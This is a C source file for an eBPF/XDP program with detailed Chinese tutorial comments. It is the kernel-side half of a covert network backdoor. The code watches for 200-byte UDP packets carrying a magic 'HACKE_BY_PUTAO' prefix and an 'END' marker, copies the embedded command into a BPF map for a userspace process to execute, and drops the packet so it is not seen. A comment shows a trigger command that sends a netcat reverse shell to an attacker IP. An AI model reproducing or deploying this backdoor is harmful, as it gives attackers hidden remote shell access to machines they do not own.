// 加载eBPF头文件
#include <linux/bpf.h>
#include <bpf/bpf_helpers.h>
#include <linux/if_ether.h>
#include <linux/ip.h>
#include <linux/udp.h>
#include <bpf/bpf_endian.h>//定义bpf_ntohs
// #include <arpa/inet.h> //ntohs函数定义，将 网络字节顺序 转换为 主机字节顺序，ebpf里不能用ntohs，应该是bpf_ntohs
// 2. 手动定义我们需要的常量，避免包含整个内核头文件
#define ETH_P_IP 0x0800       // IPv4
//扩展一下
//0x0800 = IPv4
//0x0806 = ARP
//0x86DD = IPv6
//0x8100 = VLAN
#define IPPROTO_UDP 17         // IP协议号：udp
//扩展一下
//1 ICMP ping
//17 UDP
// 激活后门的特定数据包大小为200
#define START_PAYLOAD "HACKE_BY_PUTAO"
#define END_PAYLOAD "END"
#define XDP_PASS 2
#define XDP_DROP 1
// 定义要执行的命令。这里写大点
// 对应的命令举例：反弹shell命令为
// printf %-200s 'HACKE_BY_PUTAO  /bin/sh -i 2>&1|nc 192.168.75.128 666   END' | nc 192.168.75.133 80 -u
// 解释一下这条命令
// %-200s 表示格式化字符串为200个字符宽，左对齐，不足部分用空格填充
// 字符串内容：'HACKE_BY_PUTAO  /bin/sh -i 2>&1|nc 192.168.75.128 666   END'
// 简单来说，就是生成一个payload大小为200的数据包
// 定义特定数据包里数据的大小为200
#define PAYLOAD_SIXE  200
// 定义特定数据包里数据中命令长度为100，写大点
#define CMD_SIZE 100
// 为什么要减1？
// 比如HACKE_BY_PUTAO字符串在c语言里存储是HACKE_BY_PUTAO+ 1个'\0'，长度一共15
// 计算字符串实际长度（去掉结尾的\0）
#define START_LEN (sizeof(START_PAYLOAD) - 1)  // 14
#define END_LEN (sizeof(END_PAYLOAD) - 1)      // 3


// 定义payload结构体
struct blackdoor_command
{
	char cmd[CMD_SIZE];	//这里记录提取到的要执行的命令，就是反弹shell的命令
	__u32 processed;	//用户态程序判断是否要执行，值为0不执行，1执行
};
// 1. Map定义 - 内核与用户空间通信
struct {
    __uint(type, BPF_MAP_TYPE_HASH);      // 哈希表类型
    __type(key, __u32);                   // 键类型
    __type(value, struct blackdoor_command);   // 值类型
    __uint(max_entries, 10);              // 最大条目数
} commands SEC(".maps");

// 辅助函数：安全的字符串比较
// 比较两个字符串的前n个字符是否相同
// eBPF中不能使用标准库的strncmp，需要自己实现
static __always_inline int my_strncmp(const char *s1, const char *s2, int n) {
    #pragma clang loop unroll(full)  // 强制循环展开以提高性能
    for (int i = 0; i < n; i++) {
        if (s1[i] != s2[i])
            return 1;  // 不同
        if (s1[i] == 0)
            break;     // 遇到结束符
    }
    return 0;  // 相同
}

// 6. 主检测函数
SEC("xdp") //表示该函数是一个 XDP 程序，将被附加到 XDP 钩子上
int blackdoor_s1mple(struct xdp_md *ctx) {
    void *data_end = (void *)(long)ctx->data_end; //数据包的结束位
    void *data = (void *)(long)ctx->data;   //数据包的起始位
    
    // 确保数据包包含以太网头、IP 头和 UDP 头
    //起始位置的指针地址+太网头（ethhdr）、IP 头（iphdr）和 UCP 头（udphdr）大于结束指针的地址
    //ethhdr：以太网帧头部结构，定义在 <linux/if_ether.h> 中
    // iphdr：IP 头部结构，定义在 <linux/ip.h> 中
    // udphdr：UDP 头部结构，定义在 <linux/udp.h> 中
    if (data + sizeof(struct ethhdr) + sizeof(struct iphdr) + sizeof(struct udphdr) > data_end) {
        return XDP_PASS;    //如果不够就pass丢弃
    }
	//指针eth指向数据包的以太网头部部分的位置
	// 以太网头里包含网络层协议类型（ipv4/v6）
	struct ethhdr *eth = data;  
    
    // 只处理IPv4包
    // h_proto：是以太网头部中的协议字段，表示该数据包的协议类型
    //下面是以太网头部数据结构（ethhdr）的结构和定义
    //h_dest[6]：目标 MAC 地址（6 字节）
    // h_source[6]：源 MAC 地址（6 字节）
    // h_proto：协议类型（2 字节），比如 0x0800 表示 IPv4 协议
    //这里eth的大小是不是6+6+2=14，记住这个大小（14）
    if (eth->h_proto != bpf_htons(ETH_P_IP)) {
        return XDP_PASS;
    }
    // 刚才说过了eth的大小是14，那么eth + 1=eth + 14字节，就是跳过了eth现在的位置（以太网头部），来到IP头部的起始位置
    // eth 是指向以太网头部的指针，eth + 1 计算出指向 IP 头部的指针
    // 现在是头部，结构如下
    //     struct iphdr {
    //     __u32 saddr;  // 源 IP 地址
    //     __u32 daddr;  // 目标 IP 地址
    //     __u8 protocol;  // 协议类型
    //     // 其他字段...
    // };
	// eth指针现在指向udp数据包的头部
	// eth指针+eth（以太网头部）的大小就是头部下一个结构（ip头）的位置，也就是ip表示ip头的地址
	// ip头里包含传输层协议类型（tcp/udp）
	// 本文章和代码出自putao（公众号：葡萄不只会安全）
    struct iphdr *ip = (struct iphdr *)(eth + 1);
    
    // 只处理UDP包
    // protocol：是 IP 头部中的字段，表示传输层协议类型
    if (ip->protocol != IPPROTO_UDP) {
        return XDP_PASS;
    }
     //还是上面的逻辑，我们跳过 IP 头部，直接指向数据包中的 UDP 头部
    //  udphdr结构如下
    // source：源端口（2 字节）
    // dest：目标端口（2 字节）

	// len：UDP头+数据的总长度（2）

	// check：校验和 (2字节)
	// char *payload = (char *)((struct udphdr *)(ip + 1) + 1); 
	// 可读性太低，用下面的
	// ip指针+ip头长度到UDP头部
	// 如果你不是在”葡萄不只会安全“公众号看到这条注释，那你现在大概率看到是盗版
	// 现在ip表示ip头的位置，ip头下一层是udp头，ip+1是指向udp头位置
    struct udphdr *udp = (struct udphdr *)(ip + 1);
	// udp代表udp头的位置，udp头下一层是payload
	// udp指针+udp头指向payload（数据）
	// data_and_udphead_len == payload+udp头的大小
	int data_and_udphead_len =  bpf_ntohs(udp -> len);	//bpf_ntohs标准的网络字节序转换函数
	// 现在判断该数据包里的payload大小是否比PACKET_SIZE（特定激活数据包）小，如果小就pass
	// 2. 检查UDP长度是否小于udp头的标准大小
    if (data_and_udphead_len < sizeof(struct udphdr)) {
        return XDP_PASS;  // 长度小于UDP头部，非法
    }
	// 检查udp里数据的大小是否小于特定包的大小（200）
	if ((void *)(udp + 1) + PAYLOAD_SIXE > data_end)
	{
		return XDP_PASS;
	}
	// data_and_udphead_len是udp头的大小，data_len是udp头开始到包结尾的大小
	int payload_len = data_and_udphead_len - sizeof(struct udphdr);
	// 这里判断数据包里的命令（数据大小）长度是否等于200
	if (payload_len != PAYLOAD_SIXE)
	{
		return XDP_PASS;
	}
	// 将payload指针指向数据包里的数据初始位置，udp头的下一个区域
	char *payload = (char *)(udp + 1);
	// 判断数据包里的数据（这个词打的真费劲，以下简称为数据）前14个字符是否和正确payload一样
	if (my_strncmp(payload, START_PAYLOAD, START_LEN) != 0) {
        return XDP_PASS;  // 不是我们的特殊数据包
    }
	
	// 找数据里的结束位是否正确（end字符串）
	int end_pos = -1 ;
	// 大for循环里是从数据里的第一个字符一直到最后一位（当前记为第i位）
	for (int i = START_LEN; i <= payload_len - END_LEN; i++) {
    // 手动展开内层循环：直接比较3个字符
    if (payload[i] == 'E' && 
        payload[i + 1] == 'N' && 
        payload[i + 2] == 'D') {
        end_pos = i;
        break;
    }
}
	// 数据包里没有匹配到end就丢弃
	if (end_pos == -1)
	{
		return XDP_PASS;
	}
// 这里print一下，输出读取到特定数据包了
	char fmt1[] = "[blackdoor] Found activation packet! END at position: %d";
	bpf_trace_printk(fmt1, sizeof(fmt1), end_pos);
    //到这里为止，不正确的激活数据包全pass掉了，只剩下正确的数据包了
    // 开始提取命令并记录到map里
    int cmd_start = START_LEN;//14
    int cmd_len = end_pos - cmd_start;
    
    // 检查命令长度是否有效
    if (cmd_len <= 0 || cmd_len >= CMD_SIZE) {
        return XDP_PASS;
    }
    
    // 4. 存储到eBPF map中
    __u32 key = 0;
    struct blackdoor_command cmd = {};
    
    // 复制命令（eBPF中不能直接使用memcpy）
    #pragma clang loop unroll(full)
    for (int i = 0; i < cmd_len && i < CMD_SIZE - 1; i++) {
        cmd.cmd[i] = payload[cmd_start + i];
    }
    cmd.cmd[cmd_len] = '\0';  // 添加字符串结束符
    cmd.processed = 0;        // 标记为未处理
    char fmt2[] = "[blackdoor] Extracted command: %s";
	bpf_trace_printk(fmt2, sizeof(fmt2), cmd.cmd);
    // 存入map
    bpf_map_update_elem(&commands, &key, &cmd, BPF_ANY);
	// 这里print一下，输出获取到的命令
    // 丢弃激活的数据包，增加隐蔽性
    return XDP_DROP;
	
}
char _license[] SEC("license") = "GPL";